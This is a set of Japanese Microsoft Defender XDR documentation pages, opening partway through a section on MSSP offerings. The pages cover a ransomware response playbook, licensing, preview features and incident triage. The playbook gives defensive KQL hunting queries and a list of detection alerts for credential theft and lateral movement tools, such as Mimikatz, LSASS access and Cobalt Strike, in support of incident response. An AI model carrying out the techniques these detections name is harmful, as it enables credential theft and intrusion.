- Microsoft Sentinel データ レイク プラットフォームと SOC 運用の継続的な管理を提供し、セキュリティ保護の機会を強化することで、顧客がデータ インジェストとリテンション期間のコストを削減しながら、定期的な収益源を拡大できるようにします。
- 自動化された脅威のエンリッチメントと対応、分析の構築、エージェントベースのワークフローへの SOAR の進化のための AI エージェント ソリューションを開発します。

#### エージェント型 AI の使用を開始する

Microsoft Defender ポータル内のエージェント AI シナリオに関しては、顧客と関わり、MSSP オファリングを多様化する複数の機会があります。 これらの利点を、**販売**、**構築**、**使用**の3つのカテゴリに分類します。

##### 売却

顧客と連携して、次のようなエージェント ソリューションの教育、有効化、構成、実装を行うコンサルティング サービスを販売できます。

- **パートナーが開発したコンサルティング サービス** - [Microsoft Marketplace](https://learn.microsoft.com/ja-jp/partner-center/marketplace-offers/overview) を通じて利用できる従来のコンサルティング サービス。 トレーニング ワークショップ、実装エンゲージメント、評価、概念実証、または価値実証の配信を提供します。 これらのサービスは、顧客環境のセキュリティの成熟度を向上させ、スタッフのスキルと準備性を高め、実際のユース ケース シナリオで製品の投資収益率を示す優れた機会です。
- **パートナーが開発したセキュリティ サービス** – パートナーが管理するセキュリティ サービス、パートナーが管理する XDR ソリューション、その他のパートナーが開発したセキュリティ サービスなどの従来のセキュリティ サービスオファリングは、 [Microsoft Security Store](https://learn.microsoft.com/ja-jp/security/store/what-is-security-store) で利用できます。
- **Microsoft が開発したSecurity Copilot エージェント** - Defender ポータル内で利用できるMicrosoft Defender、Microsoft Sentinel、その他のセキュリティ ソリューションにまたがる Microsoft 開発のSecurity Copilot [エージェント](https://learn.microsoft.com/ja-jp/copilot/security/agents-security-copilot)。
- **パートナーが開発したSecurity Copilot エージェント** - これらのエージェントは、Microsoft Security Store を通じて購入および展開できます。 公開された独自のSecurity Copilot エージェントまたはその他のパートナー エージェントを顧客のMicrosoft Defender環境に統合できます。 詳細については、「[パートナー エージェント](https://learn.microsoft.com/ja-jp/copilot/security/agents-other)」を参照してください。

##### 建築する

Microsoft Security Store を通じて収益化できるSecurity Copilotエージェントを開発します。 エージェントは、1 回限りの購入、定期的なエージェント更新のためのサブスクリプション ベースのモデル、または無償で提供できます。 パートナー開発エージェントの種類は次のとおりです。

- **ロール/ペルソナベースのエージェント** - L1 SOC アナリストのような特定の種類のペルソナまたはロールを実行するスキルを使用して設計されています
- **シナリオ ベースのエージェント** - フィッシング、インサイダー脅威、高度な永続的な脅威 (APT) などの特定の種類のシナリオのスキルを使用して設計されています
- **製品ベースのエージェント** - Microsoft Defenderやサードパーティのセキュリティ ベンダーなどの特定の製品/ソリューションと統合するためのスキルを備えた設計

詳細については、「[エージェント開発の概要Microsoft Security Copilot](https://learn.microsoft.com/ja-jp/copilot/security/developer/custom-agent-overview)」を参照してください。

##### Use

パートナーは、パートナー[が管理する SOC オファリング](https://www.microsoft.com/security/business/find-a-partner)の一部として、顧客のMicrosoft Defender環境内でエージェントを開発しました。 これには、内部チームの拡張としてテナント内の顧客に代わって行動すること、テナントからの SOC アクティビティの実行、委任されたアクセスを通じてMicrosoft Defenderのマルチテナント機能の適用が含まれます。

### トレーニングとコミュニティ リソース

- 移行ガイド: [Microsoft Sentinel環境を Defender ポータルに移行する](https://learn.microsoft.com/ja-jp/azure/sentinel/move-to-defender)
- 方法: [Microsoft SentinelをMicrosoft Defenderに接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)
- ドキュメント: [Microsoft の統合セキュリティ運用プラットフォームのドキュメント](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)
- ブログ: [FAQ](https://nam06.safelinks.protection.outlook.com/?url=https%3A%2F%2Ftechcommunity.microsoft.com%2Fblog%2Fmicrosoftsentinelblog%2Ffrequently-asked-questions-about-the-unified-security-operations-platform%2F4212048&amp;data=05%7C02%7Ccatarinal%40microsoft.com%7Cdde550170daf4040099b08dd79270483%7C72f988bf86f141af91ab2d7cd011db47%7C1%7C0%7C638799930724641836%7CUnknown%7CTWFpbGZsb3d8eyJFbXB0eU1hcGkiOnRydWUsIlYiOiIwLjAuMDAwMCIsIlAiOiJXaW4zMiIsIkFOIjoiTWFpbCIsIldUIjoyfQ%3D%3D%7C0%7C%7C%7C&amp;sdata=TDXvftXRO1kjSkiZHRYFg2%2Fj1Sd%2FHCENeQeuMJHSr2Q%3D&amp;reserved=0) | [FAQ 2](https://nam06.safelinks.protection.outlook.com/?url=https%3A%2F%2Ftechcommunity.microsoft.com%2Fblog%2Fmicrosoftsentinelblog%2Funified-security-operations-platform---technical-faq%2F4189136&amp;data=05%7C02%7Ccatarinal%40microsoft.com%7Cdde550170daf4040099b08dd79270483%7C72f988bf86f141af91ab2d7cd011db47%7C1%7C0%7C638799930724651830%7CUnknown%7CTWFpbGZsb3d8eyJFbXB0eU1hcGkiOnRydWUsIlYiOiIwLjAuMDAwMCIsIlAiOiJXaW4zMiIsIkFOIjoiTWFpbCIsIldUIjoyfQ%3D%3D%7C0%7C%7C%7C&amp;sdata=N0Et6VOIFEU%2BMk76jVP%2Fdt3Cjrm%2FqamZPvfgNCRqNnU%3D&amp;reserved=0)
- 機能の違い: [Microsoft Defender ポータルでのMicrosoft Sentinel](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-defender-portal)
- アラートの関連付けとインシデントのマージ: [Microsoft Defender ポータルでのアラートの関連付けとインシデントのマージ](https://learn.microsoft.com/ja-jp/defender-xdr/alerts-incidents-correlation)
- 新機能: [Microsoft の統合 SecOps プラットフォームの新機能](https://learn.microsoft.com/ja-jp/defender-xdr/whats-new)
- Microsoft Sentinelを Microsoft Defender – 10 ビデオ シリーズ[に切り替え](https://www.youtube.com/playlist?list=PL3ZTgFEc7Lyska6WLWBzc8sob-kYA2jPj):
- 記録されたウェビナー:

    - [統合 SOC プラットフォームへの移行: SOC プロフェッショナル向けのディープ ダイブと対話型 Q&A](https://www.youtube.com/watch?v=WIM6fbJDkK4)
    - [Microsoft Sentinelの最新機能を使用した統合 SecOps エクスペリエンス](https://www.bing.com/videos/riverview/relatedvideo?&amp;q=Microsoft+Unified+SecOps+&amp;&amp;mid=9F8503C52E0CADCA16ED9F8503C52E0CADCA16ED&amp;&amp;FORM=VRDGAR)
    - [Microsoft Sentinelと統合セキュリティ運用プラットフォームの新機能](https://www.youtube.com/watch?v=bPGI8Yu9ReA)
    - [統合 SecOps の機能のロックを解除する: 複数のワークスペースとテナントをマスターする](https://www.youtube.com/watch?v=4MeLsbTT3Uk)
    - ケース管理: [統合 SecOps プラットフォームでの](https://www.youtube.com/watch?v=7s1ZHiEfzws&amp;t=4s)[新しいケース管理機能](https://www.youtube.com/watch?v=G-vfMJSL11g&amp;list=PLmAptfqzxVEVeZJO1kj4wiUVhCPfCa0Fm)とケース管理の探索
- セキュリティ コミュニティに参加する: https://aka.ms/SecurityCommunity
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/playbook-responding-ransomware-m365-defender"} -->
## ランサムウェア攻撃への対応 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/playbook-responding-ransomware-m365-defender
- Summary: この記事では、ランサムウェア攻撃に対応するための一般化されたプレイブックを提供します。

注:

Microsoft Defender XDR を体験してみませんか? [Microsoft Defender XDR の評価とパイロット](https://learn.microsoft.com/ja-jp/defender-xdr/eval-overview?ocid=cx-docs-MTPtriallab)の方法についての詳細情報。

ランサムウェア攻撃を受けていると思われる場合、または現在ランサムウェア攻撃を受けていると思われる場合は、すぐにインシデント対応チームと安全な通信を確立します。 攻撃を中断し、ダメージを軽減するために、次の応答フェーズを実行できます。

- 調査と封じ込め
- 根絶と回復

この記事では、ランサムウェア攻撃に対応するための一般化されたプレイブックを提供します。 この記事で説明されている手順とタスクを、独自のセキュリティ操作プレイブックに適応することを検討してください。 注: ランサムウェア攻撃の防止については、「ランサムウェア [の防止をすばやく展開する](https://learn.microsoft.com/ja-jp/security/ransomware/protect-against-ransomware)」を参照してください。

### 封じ込め

封じ込めと調査は可能な限り同時に行う必要があります。ただし、封じ込めをすばやく実現することに焦点を当てる必要があるため、調査する時間が長くなります。 これらの手順は、攻撃の範囲を特定し、影響を受けるエンティティ (ユーザー アカウントやデバイスなど) のみに分離するのに役立ちます。

#### 手順 1: インシデントのスコープを評価する

この質問とタスクの一覧を実行して、攻撃の範囲を検出します。 Microsoft Defenderは、影響を受けたまたはリスクのあるすべての資産を統合的に表示し、インシデント対応の評価を支援します。 詳細は[Microsoft Defenderによるインシデント対応](https://learn.microsoft.com/ja-jp/defender-xdr/incidents-overview)をご覧ください。 インシデント内のアラートと証拠リストを使用して、以下を決定できます。

- 侵害される可能性のあるユーザー アカウントはどれですか?
    - ペイロードの配信に使用されたアカウントはどれですか?
- [どのオンボードデバイス](https://learn.microsoft.com/ja-jp/defender-endpoint/investigate-machines)と[検出されたデバイスが](https://learn.microsoft.com/ja-jp/defender-endpoint/device-discovery)影響を受け、どのように影響を受けますか?
    - 発信元デバイス
    - 影響を受けたデバイス
    - 疑わしいデバイス
- インシデントに関連付けられているネットワーク通信を特定します。
- 影響を受けるアプリケーションはどれですか?
- どのようなペイロードがばらまかれましたか?
- 攻撃者は侵害されたデバイスとどのように通信していますか? (ネットワーク保護を [有効にする](https://learn.microsoft.com/ja-jp/defender-endpoint/enable-network-protection)必要があります):
    - [インジケーター ページ](https://learn.microsoft.com/ja-jp/defender-endpoint/indicator-ip-domain#create-indicators-for-ips-and-urlsdomains)に移動して、IP と URL のブロックを追加します (その情報がある場合)。
- ペイロードの配信媒体は何でしたか？

#### 手順 2: 既存のシステムを保持する

既存のシステムを攻撃から保護するには、次のタスクと質問の一覧を実行します。

- オンライン バックアップがある場合は、攻撃が含まれていると確信できるまで、ネットワークからバックアップ システムを切断することを検討してください。 [ランサムウェアから保護するためのバックアップと復元の計画を](https://learn.microsoft.com/ja-jp/azure/security/fundamentals/backup-plan-to-protect-against-ransomware)参照してください。
- ランサムウェアの展開が現在発生している場合、または差し迫った展開が予想される場合:
    - 攻撃の一部であると思われる[特権アカウントとローカル アカウントを一時停止](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-users)します。 これは、Microsoft Defender ポータルのインシデントのプロパティの [**ユーザー**] タブから行うことができます。
    - [すべてのリモート ログオン セッション](https://learn.microsoft.com/ja-jp/defender-for-identity/playbook-domain-dominance)を停止します。
    - 侵害されたユーザー アカウントのパスワードをリセットし、侵害されたユーザー アカウントのユーザーに再度サインインするように要求します。
    - 侵害される可能性のあるユーザー アカウントでも同じ操作を行います。
    - 共有ローカル アカウントが侵害された場合は、IT 管理者に、公開されているすべてのデバイスでパスワードの変更を強制できるようにします。 Kusto クエリの例:

```kusto
DeviceLogonEvents | where DeviceName  contains (AccountDomain) | take 10
```

- まだ分離されておらず、重要なインフラストラクチャの一部ではないデバイスの場合:
    - 侵害されたデバイスをネットワークから分離しますが、シャットダウンしないでください。
    - 発信元デバイスまたはスプレッダー デバイスを特定する場合は、最初にデバイスを分離します。
- 分析のために侵害されたシステムを保持します。

#### 手順 3: 拡散を防ぐ

この一覧を使用して、攻撃が追加のエンティティに拡散されないようにします。

- 共有ローカル アカウントが攻撃で使用されている場合は、 [ローカル アカウントのリモート使用をブロック](https://techcommunity.microsoft.com/t5/microsoft-security-baselines/blocking-remote-use-of-local-accounts/ba-p/701042)することを検討してください。
    - ローカル管理者であるすべてのネットワーク ログオンに対する Kusto クエリ:

```kusto
DeviceLogonEvents
| where IsLocalAdmin == true and AccountDomain == DeviceName
| extend IsLocalLogon = tobool(todynamic(AdditionalFields).IsLocalLogon)
| where IsLocalLogon==false
```

- RDP 以外のログオンに対する Kusto クエリ (ほとんどのネットワークではより現実的):

```kusto
DeviceLogonEvents
| where IsLocalAdmin == true and AccountDomain == DeviceName and LogonType != 'RemoteInteractive'
| extend IsLocalLogon = tobool(todynamic(AdditionalFields).IsLocalLogon)
| where IsLocalLogon==false
```

- 検疫し、感染したファイルのインジケーターを追加します。
- ウイルス対策ソリューションが最適な保護状態で構成できることを確認します。 Microsoft Defenderウイルス対策の場合、これには次が含まれます。
    - [リアルタイム保護](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-real-time-protection-microsoft-defender-antivirus) が有効になっています。
    - [改ざん防止](https://learn.microsoft.com/ja-jp/defender-endpoint/tamper-protection-overview) が有効になっています。 Microsoft Defender ポータルで、[**設定] &gt; [エンドポイント] &gt; [詳細設定] &gt; [改ざん防止**] を選択します。
    - [攻撃面の縮小ルール](https://learn.microsoft.com/ja-jp/defender-endpoint/enable-attack-surface-reduction) が有効になっています。
    - [クラウド保護](https://learn.microsoft.com/ja-jp/defender-endpoint/cloud-protection-configure) が有効になっています。
- Exchange ActiveSyncとOneDrive 同期を無効にします。
    - メールボックスのExchange ActiveSyncを無効にするには、「[Exchange OnlineのユーザーのExchange ActiveSyncを無効にする方法](https://learn.microsoft.com/ja-jp/exchange/recipients-in-exchange-online/manage-user-mailboxes/enable-or-disable-exchange-activesync)」を参照してください。
    - メールボックスへの他の種類のアクセスを無効にするには、次を参照してください。
        - [メールボックスの MAPI を有効または無効にします](https://learn.microsoft.com/ja-jp/exchange/recipients-in-exchange-online/manage-user-mailboxes/enable-or-disable-mapi)。
        - [ユーザーの POP3 または IMAP4 アクセスを有効または無効にします](https://learn.microsoft.com/ja-jp/exchange/clients-and-mobile-in-exchange-online/pop3-and-imap4/enable-or-disable-pop3-or-imap4-access)。
    - OneDrive 同期を一時停止すると、感染する可能性のあるデバイスによってクラウド データが更新されるのを防ぐことができます。 詳細については、「 [OneDrive で同期を一時停止および再開する方法](https://support.microsoft.com/office/how-to-pause-and-resume-sync-in-onedrive-2152bfa4-a2a5-4d3a-ace8-92912fb4421e)」を参照してください。
- 影響を受けるシステムに関連するパッチと構成の変更を適用します。
- 内部コントロールと外部コントロールを使用してランサムウェア通信をブロックします。
- キャッシュされたコンテンツを消去する

### 調査

このセクションを使用して、攻撃を調査し、対応を計画します。

#### 現在の状況を評価する

- ランサムウェア攻撃を最初に認識した理由は何ですか?
    - IT スタッフが、バックアップが削除されていること、ウイルス対策アラート、エンドポイント検出と応答 (EDR) アラート、疑わしいシステムの変更など、初期の脅威を特定した場合は、通常、この記事で説明する封じ込めアクションによって、攻撃を阻止するための迅速な決定的な対策を講じることが多くなります。
- インシデントについて最初に知った日付と時刻は何ですか?
    - その日付にデバイスにインストールされなかったシステムとセキュリティの更新プログラムは何ですか? これは、他のデバイスで対処できるように、どのような脆弱性が利用された可能性があるかを理解するために重要です。
    - その日付に使用されたユーザー アカウントは何ですか?
    - その日付以降に作成された新しいユーザー アカウントは何ですか?
    - インシデントが発生した時間の前後に自動的に開始するために追加されたプログラムは何ですか?
- 攻撃者が現在システムにアクセスしていることを示していますか?
    - 異常なアクティビティが発生している疑いのある侵害されたシステムはありますか?
    - 敵対者が積極的に使用しているように見える、侵害された疑いのあるアカウントはありますか?
    - EDR、ファイアウォール、VPN、Web プロキシ、およびその他のログにアクティブなコマンド アンド コントロール (C2) サーバーの証拠はありますか?

#### ランサムウェア プロセスを特定する

- [高度なハンティング](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview)を使用して、他のデバイスのプロセス作成イベントで識別されたプロセスを検索します。

#### 感染したデバイスで公開されている資格情報を探す

- 資格情報が侵害される可能性があるユーザー アカウントの場合は、アカウント パスワードをリセットし、ユーザーにもう一度サインインするように要求します。
- 次の IOA は、横移動を示している可能性があります。

クリックして展開

- 疑わしい探索コマンド
- MLFileBasedAlert
- IfeoDebuggerPersistence
- 疑わしいリモートファイルのドロップと実行
- 探索用 Windows コマンド
- IoaStickyKeys
- ミミカッツ Defender アンプ
- PARINACOTA が使用するネットワーク スキャン ツール
- DefenderServerAlertMSSQLServer
- SuspiciousLowReputationFileDrop
- SuspiciousServiceExecution
- 管理者ユーザーの追加
- MimikatzArtifactsDetector
- Scuba-WdigestEnabledToAccessCredentials
- DefenderMalware
- MLSuspCmdBehavior
- MLSuspiciousRemoteInvocation
- 不審なリモートコンポーネント呼び出し
- 不審なWMIプロセス作成
- MLCmdBasedWithRemoting
- LSASS へのプロセスアクセス
- 疑わしい Rundll32 プロセスの実行
- BitsAdmin
- DefenderCobaltStrikeDetection
- DefenderHacktool
- IoaSuspPSCommandline
- Metasploit
- MLSuspToolBehavior
- パスワードのレジストリ照会
- SuspiciousWdavExclusion
- ASEPRegKey
- CobaltStrikeExecutionDetection
- DefenderBackdoor
- Defender の不審な動作アクティビティ
- Defender マルウェア実行
- DefenderServerAlertDomainController
- DupTokenPrivilegeEscalationDetector
- FakeWindowsBinary
- IoaMaliciousCmdlets
- LivingOffTheLandBinary
- MicrosoftSignedBinaryAbuse
- MicrosoftSignedBinaryScriptletAbuse
- MLFileBasedWithRemoting
- MLSuspSvchostBehavior
- 機密メモリの読み取り
- リモート コード インジェクション - IR 有効
- Scuba-EchoSeenOverPipeOnLocalhost
- Scuba-SuspiciousWebScriptFileDrop
- odbcconf による疑わしい DLL 登録
- 疑わしい DPAPI アクティビティ
- 疑わしい Exchange プロセスの実行
- 不審なスケジュールされたタスクの起動
- SuspiciousLdapQueryDetector
- 不審なスケジュールされたタスクの登録
- 信頼されていないアプリケーションが RDP 接続を開く

#### インシデントが原因で利用できない基幹業務 (LOB) アプリを特定する

- アプリには ID が必要ですか?
    - 認証はどのように実行されますか?
    - 証明書やシークレットなどの資格情報はどのように保存および管理されますか?
- アプリケーションの評価されたバックアップ、その構成、およびそのデータは使用できますか?
- セキュリティ侵害発生時の復旧手順を策定します。

### 根絶と回復

脅威を根絶し、破損したリソースを回復するには、次の手順を使用します。

#### 手順 1: バックアップを確認する

オフライン バックアップがある場合は、ランサムウェア ペイロード (マルウェア) を環境から削除した後、および Microsoft 365 テナントに不正なアクセスがないことを確認した後に、暗号化されたデータを復元できます。

#### 手順 2: インジケーターを追加する

既知の攻撃者通信チャネルをインジケーターとして追加し、ファイアウォール、プロキシ サーバー、エンドポイントでブロックします。

#### 手順 3: 侵害されたユーザーをリセットする

既知の侵害されたユーザー アカウントのパスワードをリセットし、新しいサインインを必要とします。

- Domain Admins グループのメンバーなど、広範な管理権限を持つ特権アカウントのパスワードをリセットすることを検討してください。
- ユーザー アカウントが攻撃者によって作成された可能性がある場合は、アカウントを無効にします。 インシデントに対してセキュリティ フォレンジックを実行する計画がない限り、アカウントを削除しないでください。

#### 手順 4: 攻撃者のコントロール ポイントを分離する

企業内の既知の攻撃者コントロール ポイントをインターネットから分離します。

#### 手順 5: マルウェアを削除する

影響を受けるデバイスからマルウェアを削除します。

- ランサムウェアに関連付けられているペイロードを検出して削除するために、疑わしいすべてのコンピューターとデバイスで完全な現在のウイルス対策スキャンを実行します。
- データまたはマップされたネットワーク ドライブのターゲットを同期するデバイスをスキャンすることを忘れないでください。

#### 手順 6: クリーンアップされたデバイス上のファイルを回復する

クリーンされたデバイス上のファイルを回復します。

- Windows 7 の Windows 11、Windows 10、Windows 8.1、および System Protection で[ファイル履歴](https://support.microsoft.com/help/17128)を使用して、ローカル のファイルとフォルダーの回復を試みることができます。

#### 手順 7: OneDrive for Businessでファイルを回復する

OneDrive for Business内のファイルを回復します。

- OneDrive for Business のファイルの復元機能では、過去 30 日以内の任意の時点に OneDrive 全体を復元できます。 詳細については、「[OneDrive を復元する](https://support.microsoft.com/office/restore-your-onedrive-fa231298-759d-41cf-bcd0-25ac53eb8a15)」を参照してください。

#### 手順 8: 削除されたメールを回復する

削除された電子メールを回復します。

- まれに、ランサムウェアによってメールボックス内のすべてのメールが削除された場合は、削除されたアイテムを回復できます。 「[Exchange Onlineでユーザーのメールボックス内の削除されたメッセージを回復](https://learn.microsoft.com/ja-jp/exchange/recipients-in-exchange-online/manage-user-mailboxes/recover-deleted-messages)する」を参照してください。

#### 手順 9: Exchange ActiveSyncとOneDrive 同期を再度有効にする

- コンピューターとデバイスをクリーンアップし、データを回復したら、コンテインメントの手順 3 で以前に無効にしたExchange ActiveSyncとOneDrive 同期を再度有効にすることができます。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/prerequisites"} -->
## Microsoft Defender XDRの前提条件 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/prerequisites
- Summary: Microsoft Defender XDRのライセンス、ハードウェアとソフトウェアの要件、およびその他の構成設定について説明します

[Microsoft Defender](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-365-defender)のプロビジョニングおよび使用に関するライセンスやその他の要件について学びましょう。

### ライセンスの要件

Microsoft Defenderは、Microsoftのセキュリティ製品信号をネイティブに相関させ、セキュリティ運用チームが資産を検出、調査、対応、保護するための単一の窓を提供します。 これらのシグナルは、所有しているライセンスと、ユーザーにプロビジョニングされたアクセス権によって異なります。

これらのライセンスのいずれかを取得すれば、Microsoft Defenderポータルを通じて追加費用なしでMicrosoft Defenderの機能にアクセスできます。

- Microsoft 365 E5 または A5
- Microsoft Defender スイート アドオンを使用したMicrosoft 365 E3
- Enterprise Mobility + Security E5 アドオンを使用したMicrosoft 365 E3
- Microsoft 365 A5 セキュリティ アドオンを使用したMicrosoft 365 A3
- Windows 10 Enterprise E5 または A5
- Windows 11 Enterprise E5 または A5
- Enterprise Mobility + Security (EMS) E5 または A5
- Office 365 E5 または A5
- Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー）
- [IoT のMicrosoft Defender - エンタープライズ IoT 保護](https://learn.microsoft.com/ja-jp/defender-for-iot/enterprise-iot-licenses#enterprise-iot-licenses) (Microsoft 365 E5 (ME5) または E5 セキュリティ ライセンスを使用したエンタープライズ IoT デバイスの保護が含まれます)
- Microsoft Defender for Identity
- Microsoft Defender for Cloud Appsまたは [Cloud App Discovery](https://learn.microsoft.com/ja-jp/defender-cloud-apps/editions-cloud-app-security-aad)
- Microsoft Defender for Office 365 (プラン 2)
- Microsoft 365 Business Premium
- Microsoft Defender for Business

詳細については、[Microsoft 365 Enterprise サービス プランを参照してください](https://www.microsoft.com/licensing/product-licensing/microsoft-365-enterprise)。

注:

- 自動的な攻撃の中断には、Microsoft Defender for Endpoint Plan 2 が必要です。 詳細については、「 [自動攻撃中断機能の構成](https://learn.microsoft.com/ja-jp/defender-xdr/configure-attack-disruption)」を参照してください。
- 脅威分析には、Defender for Endpoint Plan 2 も必要です。 詳細は「[Microsoft Defenderの脅威分析](https://learn.microsoft.com/ja-jp/defender-xdr/threat-analytics)」をご覧ください。

>
> まだライセンスをお持ちでない場合 [Microsoft 365 サブスクリプションを試用する/購入する](https://learn.microsoft.com/ja-jp/microsoft-365/commerce/try-or-buy-microsoft-365)

#### 既存のライセンスを確認する

Microsoft 365 管理センター ([admin.microsoft.com](https://admin.microsoft.com/)) に移動して、既存のライセンスを表示します。 管理センターで、[**課金**] &gt; [**ライセンス**] の順に移動します。

注:

ライセンス情報を表示するには、Microsoft Entra ID で**課金管理者**またはそれ以上の[ロール](https://learn.microsoft.com/ja-jp/azure/active-directory/roles/permissions-reference)が割り当てられている必要があります。 アクセスの問題が発生した場合は、グローバル管理者にお問い合わせください。

### 必要なアクセス許可

Microsoft Defenderを有効にするには、少なくともMicrosoft Entra IDで**セキュリティ管理者**である必要があります。 Microsoft Defenderを使用するために必要な役割のリストや、データへのアクセス規制については、「[Microsoft Defenderへのアクセス管理](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-permissions)」をご覧ください。

重要

Microsoft では、アクセス許可が可能な限りで少ないロールを使用することをお勧めします。 アクセス許可の低いアカウントを使用すると、組織のセキュリティが向上します。 グローバル管理者は高い特権を持つロールであり、既存のロールを使用できない場合の緊急時に限定する必要があります。

### ブラウザー要件

Microsoft Edge、Internet Explorer 11、またはHTML5準正のウェブブラウザを使って、Microsoft DefenderポータルでMicrosoft Defenderにアクセスできます。

### 米国 GCC、GCC High、およびその他の米国政府機関での利用可能性

米国政府の顧客に関する情報については、米国[政府の顧客向けMicrosoft Defender](https://learn.microsoft.com/ja-jp/defender-xdr/usgov)をご覧ください。

現在、統合Microsoft Defender機能へのMicrosoft Defender for Office 365統合は、以下のOffice 365データセンターの顧客には利用できません。

- ノルウェー
- 南アフリカ
- アラブ首長国連邦
- スウェーデン
- シンガポール
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/preview"} -->
## Microsoft Defender XDR のプレビュー機能 - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/preview
- Summary: Microsoft 365 セキュリティの新機能について学ぶ

Microsoft Defender XDR サービスは、新機能の機能強化と機能を含むように常に更新されています。

Microsoft Defender XDR プレビュー リリースの新機能について説明し、プレビュー エクスペリエンスを有効にして、今後の機能を初めて試してください。

一般公開されている新機能の詳細については、「[Microsoft Defender XDRの新機能](https://learn.microsoft.com/ja-jp/defender-xdr/whats-new)」を参照してください。

### 知っておく必要があること

パブリック プレビューの機能を使用する場合、その機能について次の点を理解している必要があります。

- 機能が制限されている可能性がある。 たとえば、その機能が 1 つのプラットフォームにのみ適用される場合があります。
- 通常、その機能の一般提供 (GA) が開始される前に機能変更が行われる。
- Microsoft によって完全にサポートされている。
- 一部の地理的リージョンまたはクラウド環境でのみ利用可能な場合がある。 たとえば、その機能が政府機関向けクラウドには存在しない場合があります。
- プレビュー段階の個々の機能には、使用とサポートに関してさらに制限がある場合があります。 そのような場合、この情報は通常、機能のドキュメントに記載されています。
- プレビュー バージョンには標準のサポート レベルが用意されており、運用環境で使用できます。

### 必要なアクセス許可

次のMicrosoft Entraロールが割り当てられているアカウントは、Microsoft Defender XDR プレビュー機能を有効にすることができます。

- グローバル管理者
- セキュリティ管理者
- セキュリティ オペレーター

### プレビュー機能を有効にする

プレビュー機能を有効にして、新機能を初めて試してください。 フィードバックは貴重であり、機能が一般公開される前に全体的なエクスペリエンスを向上させるのに役立ちます。

Microsoft Defender ポータルで、[**設定] &gt; Microsoft Defender XDR &gt; [全般] &gt; [プレビュー機能**] に移動し、[プレビュー機能] を選択してオンにします。

プレビュー機能が既に有効になっていて、Microsoft Defender for Business、Microsoft Defender for Endpoint、またはMicrosoft Defender for Cloud Appsのお客様である場合は、プレビュー機能をオンまたはオフにすることもできます。特定のサービスのみ。 例:

[Image: プレビュー機能の設定のスクリーンショット。]

まだプレビュー機能を有効にしていない場合は、**[システム &gt; 設定 &gt; エンドポイント &gt; 高度な機能 &gt; プレビュー機能]** ページで Defender for Business と Defender for Endpoint のプレビュー機能を管理し、**[設定 &gt; Cloud Apps &gt; 全般 &gt; プレビュー機能]** ページで Defender for Cloud Apps のプレビュー機能を管理します。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/prioritize-incident-cases"} -->
## Microsoft Defenderポータルでインシデント案件を優先順位付け - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/prioritize-incident-cases
- Summary: Microsoft Defenderポータルでインシデントケースの優先順位付け、フィルタリング、検索、カスタマイズ方法を学びましょう。

注

インシデントケースは、Microsoft Defenderポータルでのインシデント管理に推奨される経験です。 レガシーインシデント体験は引き続き利用可能です。

インシデントケースリストを使って、Microsoft Defenderポータルでインシデントケースをトリアージし、優先順位付けしましょう。 インシデントケースリストは、優先度スコア、重大度、調査状態、影響を受けた資産、アラート、タグ、所有権、期限、その他のケース詳細を用いて、どのケースが即時対応が必要なかを特定するのに役立ちます。

インシデントケースを開設した後の調査ガイダンスについては、[Microsoft Defenderポータルの「インシデントケースを調査](https://learn.microsoft.com/ja-jp/defender-xdr/investigate-incident-cases)する」をご覧ください。 所有権の割り当て、ステータス更新、コメントの追加、ケースの解決や終了などのケース管理タスクについては、[Microsoft Defenderポータルの「インシデントケース管理](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incident-cases)」をご覧ください。

### 前提条件

始める前に、以下のいずれかのMicrosoft Defender統一RBAC権限を持っていることを確認してください:

- **セキュリティデータ読み取り**
- **セキュリティデータ管理**

詳細については、「[Microsoft Defender統合ロールベースのアクセス制御 (RBAC)」を](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)参照してください。

### 優先度スコアで優先順位をつける

**優先度スコア**を使って、まず対応が必要なインシデントケースを特定しましょう。 優先度スコアは、アナリストがより影響力や緊急性の高いケースに集中するのに役立ちます。

優先度スコアの価値には以下が含まれます:

- **最優先**:スコア85以上
- **中程度の優先度**: スコア 15 から 85 の間
- **低優先度**:スコア15未満

優先評価は、なぜ事件案件が優先スコアを獲得したのかを説明します。 評価には、重大度、脅威信号、影響を受けた資産、アラートの種類、MITRE技術、その他のケースコンテキストなどの要素が含まれます。

優先度スコアで優先順位付けするには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. **優先度スコア**欄を見直してください。

    [Image: 優先度スコア列と優先度スコアフィルターが強調表示された Microsoft Defender ポータル内のインシデントケースのスクリーンショット。]
5. 優先 **度**スコアでリストをソートするか、優先度スコアでフィルタリングしてください。
6. 優先評価やその他のケースの詳細を確認するために、インシデントケースの行を選択します。
7. まずは最優先度の高いインシデント事件を調査または対応のために開けてください。

### インシデントケースを絞り込む

フィルターを使って、インシデントケースリストを注意が必要なケースに集中させましょう。

利用可能なフィルターには以下が含まれます:

- ケースID
